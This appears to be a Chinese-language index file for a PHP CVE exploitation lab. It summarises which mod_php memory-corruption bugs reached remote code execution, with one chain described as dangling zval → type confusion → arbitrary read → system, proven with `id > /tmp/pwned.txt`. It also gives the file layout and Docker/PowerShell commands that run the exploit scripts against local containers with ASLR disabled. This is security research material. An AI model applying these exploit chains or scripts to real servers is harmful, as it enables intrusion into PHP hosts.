| 151113 | 收尾阶段非法 `efree`（`zend_array_destroy` → `zend_mm_panic`）+ executor 全局拆毁 | 一次性、非定向 | **未达到**——无可观测通道、对象原语不可用、破坏在收尾、缺地址泄露 |
| 150630 | **悬垂 zval 覆盖 `zend_object`** → 类型混淆 + 任意读 + 任意调用 | 可定向 UAF | **已达 RCE**（`id > /tmp/pwned.txt`） |

两者都**只影响 mod_php（apache2handler）**，PHP-FPM 与 PHP-CGI 不受影响。

### 对「能否 RCE」的量化回答

| 判据 | 151113 | 150630（12-18） | 150630（12-20） |
|---|---|---|---|
| 漏洞是否可复现 | ✅ 确定性 | ✅ 确定性（真实应用形态 30/30） | ✅ 确定性 |
| 内存破坏是否发生 | ✅ 非法 `efree` | ⚠️ 仅在手工 harness 里；真实应用形态 0/60 | ✅ 确定性（悬垂 zval） |
| 是否可控 | ❌ | ❌ 未达成（7 组 + 60 次） | ✅ 完全可控 |
| 是否跨对象 | ❌ | ❌ 未达成（0/60） | ✅ |
| 是否有写原语 | ❌ | ❌ 未达成（0/60） | ✅（字符串偏移写 / `properties_table[0]`） |
| 是否有地址泄露 | ❌ | — | ✅（libphp + libc + 堆） |
| **是否 RCE** | ❌ | ❌ | ✅ |

**结论**：150630 的 CVSS 9.2 定级**被证实**（可控 UAF → 任意命令执行）；
151113 的定级合理，但「可 RCE」在本次测试中仍未得到支持 —— 它的破坏面广而不可预测，
缺的是定向原语而不是崩溃本身。

---

## 文档状态

| 文件 | 状态 |
|---|---|
| `cve-2026-128988/README.md` | ✅ **权威**（英文，151070 格式）：根因、搭建、利用、验证结果、变体空间 |
| `cve-2026-128988/REPORT.md` | 索引（指向 README.md） |
| `cve-2026-151113/README.md` | ✅ **权威（12-20 刷新，英文，151070 格式）**：含完整 **RCE Test Analysis** 章节 —— map_ptr 根因、外层数据是泄漏非释放、损坏后能力矩阵、三条已排除路线（late-body / opcache 共享 op_array / `full_tables_cleanup` 死代码）、两个硬缺口、理想环境前提表 |
| `cve-2026-151113/previous-stage/` | 12-18 版实验台与证据（`README.md` / `REPORT.md` / `run.ps1` / `variants.json`；`out/run.log` 已删） |
| `cve-2026-150630/README.md` | ✅ **权威（12-20 刷新，英文，151070 格式）**：含完整 **RCE Test Analysis** 章节 —— 根因（为何可利用）、利用链的 10 条限制及原因、已证明/未证明、与 151113 的逐项对比 |
| `cve-2026-150630/REPORT.md` | 保留：707 行逐模式证据（§4–§8），12-18 版；新实验台见 `README.md` |
| `cve-2026-150630/previous-stage/` | 12-18 版 docroot 脚本与 `README.md`（`trigger/` 留在原处；`out/` 与 `out-console.log` 已删） |
| `cve-2026-150691/README.md` | ✅ **权威（12-18 验证实验台）**：GHSA 原文、7 个缺陷的定位与修复；顶部「Status」一节已交叉引用 `rce/` |
| `cve-2026-150691/REPORT.md` | 索引（两个实验台对照 + 当前结论） |
| **`cve-2026-150691/rce/README.md`** | ✅ **权威（12-21 RCE 实验台）**：机制、复现、撤回的误报、§5.1–§5.20 落点与剩余缺口 |
| `cve-2026-150691/rce/evidence/` | 28 份实测证据（`repro-1221.txt`、`cover8-1221.txt`、`miscompile-1221.txt`、`alias-works-1221.txt`、`copy-not-hit-1221.txt` …） |
| `cve-2026-151070/README.md` | ✅ **权威**（12/18 既有）：根因、执行链、PoC、A/B、变体空间 |
| `cve-2026-151070/REPORT.md` | 索引与交叉引用（指向 README.md） |

## 目录结构

```
PHP/                                     ← 由 php-cve-lab 重命名
├── SUMMARY.md                           ← 本文件
├── cve-2026-128988/                     README.md（权威）+ REPORT.md（索引）
│                                        minimal-{setup.sh,probe.php,ab.ps1}（已验证）
│                                        + setup.sh/probe.php/run-ab.ps1（全量扫描）
├── cve-2026-150630/                     ★ 12-20 刷新：RCE
│                                        README.md（权威）+ exploit.ps1 + evidence/ab-run.txt
│                                        docker-compose.yml + Dockerfile + apache/ + php/ + www/
│                                          www/rce.php      ← 三轮利用链（悬垂 zval → 任意读 → system）
│                                          www/prim1.php    ← 别名证明
│                                          www/prim7.php    ← size class 校准
│                                          www/sizes.php    ← 堆开销测量
│                                        REPORT.md（逐模式证据）/ trigger/（12-18 版驱动）
│                                        previous-stage/    ← 12-18 版 README 与 docroot 脚本
├── cve-2026-150691/                     README.md（12-18 验证实验台）+ REPORT.md（索引）
│                                        evidence-*/(4×5)：verdict / summary / crash-lines / jit-bench / status-host
│                                          ← 原始 trigger.log 与 docker.log 已删
│                                        ★ 12-21 刷新：内存破坏已复现 4/4（未达 RCE）
│                                        rce/README.md（权威）+ Dockerfile + entrypoint.sh + killer.sh
│                                          apache/ + php/ + www/(10：gen/run/reset/status/jitcheck/
│                                            jitbudget/mkblob/mkblob2/mkblob3/sizes)
│                                          gdb-*.txt(17) / *.ps1(18) / evidence/(28)
├── cve-2026-151113/                     ★ 12-20 刷新：内存破坏（未达 RCE）
│                                        README.md（权威）+ exploit.ps1 + evidence/ab-run.txt
│                                        docker-compose.yml + Dockerfile + apache/ + php/ + www/
│                                          www/trigger.php + www/error.php  ← 交错顺序判据
│                                          www/input.php / hdr.php         ← php-src 原样形状
│                                          www/probe4.php / probe6.php     ← 损坏后能力探测
│                                        gdb-cmds.txt / gdb-cmds2.txt      ← 崩溃栈复现
│                                        previous-stage/    ← 12-18 版实验台（out/run.log 已删）
└── cve-2026-151070/                     README.md（权威）+ REPORT.md（索引）
                                         + app/(5) + compose/Dockerfile/init.sql
```

## 复现方式（12-20 刷新的两个实验台）

```powershell
cd PHP\cve-2026-150630
docker compose up -d --build           # 127.0.0.1:19090 (8.2.36) / :19091 (8.2.37)
powershell -NoProfile -ExecutionPolicy Bypass -File .\exploit.ps1

cd PHP\cve-2026-151113
docker compose up -d --build           # 127.0.0.1:19190 (8.2.36) / :19191 (8.2.37)
powershell -NoProfile -ExecutionPolicy Bypass -File .\exploit.ps1
```

两个脚本都会把完整的 A/B 记录写到各自的 `evidence/ab-run.txt`。
151113 的 `gdb-cmds*.txt` 需要容器带 `--cap-add=SYS_PTRACE --security-opt seccomp=unconfined`。

## 复现方式（12-21 的 150691 RCE 实验台）

```powershell
cd PHP\cve-2026-150691\rce
docker build --build-arg PHP_IMAGE=php:8.2.36-apache -t cve150691-rce:vuln .
docker run -d --name cve150691-rce-big-na --cap-add=SYS_PTRACE --security-opt seccomp=unconfined `
  -e LAB_JIT=tracing -e LAB_N=200 -e LAB_MID=40000 -e LAB_LEAF=8 -e LAB_NO_ASLR=1 `
  -p 127.0.0.1:19597:80 cve150691-rce:vuln

# 内存破坏 4/4（不挂 gdb 的 A/B）
powershell -NoProfile -ExecutionPolicy Bypass -File .\live-sweep.ps1 -Container cve150691-rce-big-na -Port 19597 -N 80
# 9/9 陈旧指针覆盖（需要 ASLR 关 + 两块 blob）
powershell -NoProfile -ExecutionPolicy Bypass -File .\cover2.ps1
```

`LAB_NO_ASLR=1` 让 `entrypoint.sh` 用 `setarch -R` 启动 Apache，消除跨轮布局漂移 ——
9/9 覆盖只在 ASLR 关闭时成立。`MaxRequestWorkers 1` 保证只有一个 child 可杀、
只有一个替代进程会对着陈旧状态编译。`gdb-*.txt` 需要 `--cap-add=SYS_PTRACE
--security-opt seccomp=unconfined`。完整记录在 `rce/README.md` 与 `rce/evidence/`。
